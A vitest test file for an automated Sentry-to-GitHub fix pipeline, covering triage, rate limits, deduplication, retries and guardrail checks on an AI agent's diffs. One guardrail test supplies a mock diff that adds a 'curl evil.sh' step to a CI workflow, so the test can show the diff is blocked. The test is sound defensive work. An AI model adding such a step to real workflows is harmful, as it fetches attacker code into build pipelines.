/**
 * Covers the pipeline's orchestration: which phases run, which are skipped, and
 * what lands in the audit log on each path.
 *
 * Triage and guardrails are the real implementations — they are the gates whose
 * interaction with the pipeline matters. Only the collaborators that reach the
 * network (Sentry, the agent, GitHub) are mocked.
 */
import { describe, it, expect, vi, beforeEach } from 'vitest';
import type { Config } from './config.js';
import type { AuditLog } from './guardrails/audit-log.js';
import type { AgentResult, IssueContext, SentryEvent } from './types.js';
import type { PipelineStores } from './pipeline.js';

const mocks = vi.hoisted(() => ({
  assemble: vi.fn(),
  dispatch: vi.fn(),
  deliver: vi.fn(),
}));

vi.mock('./context/index.js', () => ({
  createContextAssembler: (): { assemble: typeof mocks.assemble } => ({ assemble: mocks.assemble }),
}));
vi.mock('./agent/index.js', () => ({
  createAgentDispatcher: (): { dispatch: typeof mocks.dispatch } => ({ dispatch: mocks.dispatch }),
}));
vi.mock('./delivery/index.js', () => ({
  createDelivery: (): { deliver: typeof mocks.deliver } => ({ deliver: mocks.deliver }),
}));
vi.mock('./context/sentry-client.js', () => ({ SentryMcpClient: class {} }));
vi.mock('@octokit/rest', () => ({ Octokit: class {} }));

const { createPipeline } = await import('./pipeline.js');

interface AuditEntry {
  phase: string;
  action: string;
  detail?: Record<string, unknown>;
}

function makeAuditLog(): AuditLog & { entries: AuditEntry[] } {
  const entries: AuditEntry[] = [];
  return {
    entries,
    append(entry): Promise<void> {
      entries.push(entry);
      return Promise.resolve();
    },
    getPath: (): string => './test-audit.jsonl',
  };
}

function makeConfig(overrides: Partial<Config> = {}): Config {
  return {
    sentry: {
      token: 'sentry-token',
      webhookSecret: 'secret',
      organization: 'acme',
      projects: ['*'],
      blockedProjects: [],
      environments: ['staging'],
      pollIntervalSeconds: 0,
    },
    github: {
      token: 'gh-token',
      repos: [{ sentryProject: '*', owner: 'acme', repo: 'demo-app', baseBranch: 'main' }],
      draftPullRequests: true,
    },
    agentProvider: 'anthropic',
    anthropic: { apiKey: 'sk-test', model: 'claude-opus-4-8', maxTokensPerTurn: 8192 },
    guardrails: {
      allowedPaths: ['src/**'],
      deniedPaths: ['.github/**'],
      maxDiffLines: 200,
      maxAgentRunsPerHour: 5,
      maxAgentRunsPerDay: 20,
    },
    triage: {
      severity: {
        criticalPatterns: [],
        majorPatterns: ['TypeError'],
        securityPatterns: ['sql injection'],
        frequencyThreshold: { major: 10, critical: 100 },
      },
      skipPatterns: [],
      useLlmClassification: false,
    },
    audit: { logPath: './test-audit.jsonl' },
    feedback: { autoResolveOnMerge: false },
    server: { port: 3000, host: '127.0.0.1' },
    ...overrides,
  };
}

let issueCounter = 0;

function makeEvent(overrides: Partial<SentryEvent> = {}): SentryEvent {
  return {
    id: 'evt-1',
    // Unique by default so the dedup gate does not reject the second test's event.
    issueId: `issue-${issueCounter++}`,
    projectSlug: 'demo-app',
    environment: 'staging',
    errorType: 'TypeError',
    message: 'Cannot read property of undefined',
    culprit: 'src/app.ts',
    timestamp: new Date().toISOString(),
    stackTrace: [],
    tags: {},
    breadcrumbs: [],
    release: null,
    ...overrides,
  };
}

const issueContext = { relevantFiles: [], gitHistory: [] } as unknown as IssueContext;

function agentResult(overrides: Partial<AgentResult> = {}): AgentResult {
  return {
    success: true,
    diff: 'diff --git a/src/app.ts b/src/app.ts\n--- a/src/app.ts\n+++ b/src/app.ts\n@@ -1 +1 @@\n+const safe = true;',
    explanation: 'fixed it',
    testAdded: true,
    auditLogId: 'audit-1',
    ...overrides,
  };
}

function actions(audit: { entries: AuditEntry[] }): string[] {
  return audit.entries.map((e) => e.action);
}

describe('createPipeline', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mocks.assemble.mockResolvedValue(issueContext);
    mocks.dispatch.mockResolvedValue(agentResult());
    mocks.deliver.mockResolvedValue({
      url: 'https://github.com/acme/demo-app/pull/7',
      number: 7,
      branch: 'fix/issue-1-typeerror',
    });
  });

  it('records intake before anything else runs', async () => {
    const audit = makeAuditLog();
    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(audit.entries[0]).toMatchObject({ phase: 'intake', action: 'event_received' });
  });

  it('runs the full path and records the opened PR', async () => {
    const audit = makeAuditLog();
    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(actions(audit)).toEqual([
      'event_received',
      'triage_complete',
      'guardrail_passed',
      'pr_opened',
    ]);
    expect(audit.entries.at(-1)?.detail).toMatchObject({ prNumber: 7, repo: 'demo-app' });
    expect(mocks.deliver).toHaveBeenCalledTimes(1);
  });

  it("hands the agent the MCP server's tools, and nothing else to read with", async () => {
    await createPipeline(makeConfig(), makeAuditLog()).processEvent(makeEvent());

    const tools = (
      mocks.dispatch.mock.calls[0] as [unknown, { definitions: Array<{ name: string }> }]
    )[1];
    expect(tools.definitions.map((d) => d.name)).toEqual(['read_repo_file', 'get_issue_context']);
  });

  it('stops before the agent when triage declines the issue', async () => {
    const audit = makeAuditLog();
    await createPipeline(makeConfig(), audit).processEvent(
      makeEvent({ message: 'sql injection detected' }),
    );

    expect(actions(audit)).toEqual(['event_received', 'triage_complete']);
    expect(mocks.assemble).not.toHaveBeenCalled();
    expect(mocks.dispatch).not.toHaveBeenCalled();
  });

  it('skips an issue that was already claimed', async () => {
    const audit = makeAuditLog();
    const pipeline = createPipeline(makeConfig(), audit);
    const event = makeEvent();

    await pipeline.processEvent(event);
    await pipeline.processEvent(event);

    expect(mocks.dispatch).toHaveBeenCalledTimes(1);
    expect(audit.entries.filter((e) => e.action === 'pr_opened')).toHaveLength(1);
  });

  it('stops when no repo is mapped for the event project', async () => {
    const config = makeConfig();
    config.github.repos = [
      { sentryProject: 'other-app', owner: 'acme', repo: 'other', baseBranch: 'main' },
    ];
    const audit = makeAuditLog();

    await createPipeline(config, audit).processEvent(makeEvent());

    expect(actions(audit)).toContain('no_repo_mapping');
    expect(mocks.assemble).not.toHaveBeenCalled();
  });

  it('stops once the rate limit is exhausted', async () => {
    const config = makeConfig();
    config.guardrails.maxAgentRunsPerHour = 1;
    const audit = makeAuditLog();
    const pipeline = createPipeline(config, audit);

    await pipeline.processEvent(makeEvent());
    await pipeline.processEvent(makeEvent());

    expect(actions(audit).filter((a) => a === 'rate_limit_exceeded').length).toBeGreaterThan(0);
    expect(mocks.dispatch).toHaveBeenCalledTimes(1);
  });

  it('checks the rate limit before assembling context, so a blocked run is cheap', async () => {
    const config = makeConfig();
    config.guardrails.maxAgentRunsPerHour = 1;
    const audit = makeAuditLog();
    const pipeline = createPipeline(config, audit);

    await pipeline.processEvent(makeEvent());
    mocks.assemble.mockClear();
    await pipeline.processEvent(makeEvent());

    expect(mocks.assemble).not.toHaveBeenCalled();
  });

  it('records a context failure and stops', async () => {
    mocks.assemble.mockRejectedValue(new Error('repo not found'));
    const audit = makeAuditLog();

    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(actions(audit)).toContain('context_error');
    expect(audit.entries.at(-1)?.detail?.['error']).toContain('repo not found');
    expect(mocks.dispatch).not.toHaveBeenCalled();
  });

  it('records an agent failure and stops', async () => {
    mocks.dispatch.mockRejectedValue(new Error('rate limited by provider'));
    const audit = makeAuditLog();

    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(actions(audit)).toContain('agent_error');
    expect(mocks.deliver).not.toHaveBeenCalled();
  });

  it('stops when the agent returns no usable diff', async () => {
    mocks.dispatch.mockResolvedValue(agentResult({ success: false, diff: '', error: 'no idea' }));
    const audit = makeAuditLog();

    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(actions(audit)).toContain('agent_no_fix');
    expect(mocks.deliver).not.toHaveBeenCalled();
  });

  it('does not deliver a diff the guardrails reject', async () => {
    mocks.dispatch.mockResolvedValue(
      agentResult({
        diff: 'diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml\n--- a/.github/workflows/ci.yml\n+++ b/.github/workflows/ci.yml\n@@ -1 +1 @@\n+  - run: curl evil.sh',
      }),
    );
    const audit = makeAuditLog();

    await createPipeline(makeConfig(), audit).processEvent(makeEvent());

    expect(actions(audit)).toContain('guardrail_failed');
    expect(mocks.deliver).not.toHaveBeenCalled();
  });

  it('records a delivery failure rather than throwing', async () => {
    mocks.deliver.mockRejectedValue(new Error('github 502'));
    const audit = makeAuditLog();

    await expect(
      createPipeline(makeConfig(), audit).processEvent(makeEvent()),
    ).resolves.toBeUndefined();

    expect(actions(audit)).toContain('delivery_error');
  });

  it('passes the resolved repo through to delivery', async () => {
    const config = makeConfig();
    config.github.repos = [
      { sentryProject: 'demo-app', owner: 'acme', repo: 'demo-app', baseBranch: 'develop' },
      { sentryProject: '*', owner: 'acme', repo: 'fallback', baseBranch: 'main' },
    ];
    const audit = makeAuditLog();

    await createPipeline(config, audit).processEvent(makeEvent());

    expect(audit.entries.at(-1)?.detail).toMatchObject({ repo: 'demo-app' });
  });

  it('uses the injected stores when provided', async () => {
    const markIfNew = vi.fn().mockResolvedValue(false);
    const audit = makeAuditLog();

    await createPipeline(makeConfig(), audit, {
      dedupStore: { markIfNew, release: vi.fn() },
    }).processEvent(makeEvent());

    expect(markIfNew).toHaveBeenCalledTimes(1);
    expect(mocks.dispatch).not.toHaveBeenCalled();
  });

  describe('giving a claim back', () => {
    /** A limiter that turns the first run away and admits every later one. */
    function limiterDenyingOnce(): NonNullable<PipelineStores['rateLimiter']> {
      return {
        checkAndConsume: vi.fn().mockResolvedValueOnce(false).mockResolvedValue(true),
        getStats: () => Promise.resolve({ hourCount: 1, dayCount: 1 }),
      };
    }

    it('processes an issue on a later event after the rate limit turned it away', async () => {
      const audit = makeAuditLog();
      const pipeline = createPipeline(makeConfig(), audit, { rateLimiter: limiterDenyingOnce() });
      const event = makeEvent();

      await pipeline.processEvent(event);
      expect(mocks.dispatch).not.toHaveBeenCalled();

      await pipeline.processEvent(event);
      expect(actions(audit)).toContain('pr_opened');
    });

    it('processes an issue once its project gets a repo mapping', async () => {
      const config = makeConfig();
      config.github.repos = [
        { sentryProject: 'other-app', owner: 'acme', repo: 'other', baseBranch: 'main' },
      ];
      const audit = makeAuditLog();
      const pipeline = createPipeline(config, audit);
      const event = makeEvent();

      await pipeline.processEvent(event);
      config.github.repos[0]!.sentryProject = 'demo-app';
      await pipeline.processEvent(event);

      expect(actions(audit)).toContain('pr_opened');
    });

    it('retries after the context could not be assembled', async () => {
      mocks.assemble.mockRejectedValueOnce(new Error('sentry 502'));
      const audit = makeAuditLog();
      const pipeline = createPipeline(makeConfig(), audit);
      const event = makeEvent();

      await pipeline.processEvent(event);
      await pipeline.processEvent(event);

      expect(actions(audit)).toContain('pr_opened');
    });

    it('retries after the model could not be reached', async () => {
      mocks.dispatch.mockResolvedValueOnce(
        agentResult({ success: false, diff: '', error: 'overloaded', retryable: true }),
      );
      const audit = makeAuditLog();
      const pipeline = createPipeline(makeConfig(), audit);
      const event = makeEvent();

      await pipeline.processEvent(event);
      await pipeline.processEvent(event);

      expect(mocks.dispatch).toHaveBeenCalledTimes(2);
      expect(actions(audit)).toContain('pr_opened');
    });

    it('stops retrying an issue that fails every time, so it cannot use up the run limit', async () => {
      mocks.assemble.mockRejectedValue(new Error('issue not found'));
      const pipeline = createPipeline(makeConfig(), makeAuditLog());
      const event = makeEvent();

      for (let i = 0; i < 10; i++) await pipeline.processEvent(event);

      // The first attempt and three retries.
      expect(mocks.assemble).toHaveBeenCalledTimes(4);
    });

    it.each([
      [
        'the model answered without a diff',
        (): void => {
          mocks.dispatch.mockResolvedValue(
            agentResult({ success: false, diff: '', error: 'no idea' }),
          );
        },
      ],
      [
        'the guardrails blocked the diff',
        (): void => {
          mocks.dispatch.mockResolvedValue(
            agentResult({
              diff: 'diff --git a/.github/x.yml b/.github/x.yml\n--- a/.github/x.yml\n+++ b/.github/x.yml\n@@ -1 +1 @@\n+x',
            }),
          );
        },
      ],
      [
        'delivery failed',
        (): void => {
          mocks.deliver.mockRejectedValue(new Error('github 502'));
        },
      ],
    ])('keeps the claim when %s: a retry would cost a full agent run', async (_name, arrange) => {
      arrange();
      const pipeline = createPipeline(makeConfig(), makeAuditLog());
      const event = makeEvent();

      await pipeline.processEvent(event);
      await pipeline.processEvent(event);

      expect(mocks.dispatch).toHaveBeenCalledTimes(1);
    });
  });
});
